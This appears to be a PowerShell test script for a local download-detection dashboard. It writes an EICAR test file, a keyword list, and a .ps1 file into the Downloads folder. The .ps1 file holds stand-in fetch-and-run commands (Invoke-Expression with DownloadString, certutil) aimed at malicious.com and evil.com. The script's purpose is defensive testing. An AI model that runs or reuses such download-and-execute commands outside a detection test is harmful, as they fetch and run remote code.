# Test script to verify download detection
# This script creates test files in Downloads that should trigger alerts

Write-Host "`n🧪 Testing Download Detection..." -ForegroundColor Cyan
Write-Host "Creating test files in Downloads folder...`n" -ForegroundColor Yellow

$downloadsPath = [Environment]::GetFolderPath("MyDocuments").Replace("Documents", "Downloads")

if (-not (Test-Path $downloadsPath)) {
    Write-Host "❌ Downloads folder not found: $downloadsPath" -ForegroundColor Red
    exit 1
}

Write-Host "✓ Downloads folder: $downloadsPath" -ForegroundColor Green

# Test 1: EICAR test file (should definitely trigger)
$eicarContent = "X5O!P%@AP[4\PZX54(P^)7CC)7}`$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!`$H+H*"
$eicarPath = Join-Path $downloadsPath "eicar_test_download.txt"
$eicarContent | Out-File -FilePath $eicarPath -Encoding ASCII -NoNewline
Write-Host "✓ Created EICAR test file: eicar_test_download.txt" -ForegroundColor Green

# Test 2: Suspicious PowerShell script
$psContent = @"
powershell -enc base64encodedpayload
Invoke-Expression (New-Object Net.WebClient).DownloadString('http://malicious.com/payload')
certutil -urlcache -split -f http://evil.com/file.exe
downloadstring
"@
$psPath = Join-Path $downloadsPath "suspicious_script.ps1"
$psContent | Out-File -FilePath $psPath -Encoding UTF8
Write-Host "✓ Created suspicious PowerShell script: suspicious_script.ps1" -ForegroundColor Green

# Test 3: File with suspicious patterns
$suspiciousContent = @"
This file contains suspicious patterns:
- payload
- shellcode
- exploit
- malware distribution
- trojan horse
"@
$suspPath = Join-Path $downloadsPath "suspicious_content.txt"
$suspiciousContent | Out-File -FilePath $suspPath -Encoding UTF8
Write-Host "✓ Created suspicious content file: suspicious_content.txt" -ForegroundColor Green

Write-Host "`n✅ Test files created successfully!" -ForegroundColor Green
Write-Host "`n📊 Next steps:" -ForegroundColor Cyan
Write-Host "1. Open dashboard: http://127.0.0.1:5000" -ForegroundColor White
Write-Host "2. Click on 'Files' tab" -ForegroundColor White
Write-Host "3. Uncheck 'Show only suspicious' to see all events" -ForegroundColor White
Write-Host "4. You should see file events appear within 1-2 seconds" -ForegroundColor White
Write-Host "`nFiles should appear in the dashboard now...`n" -ForegroundColor Yellow
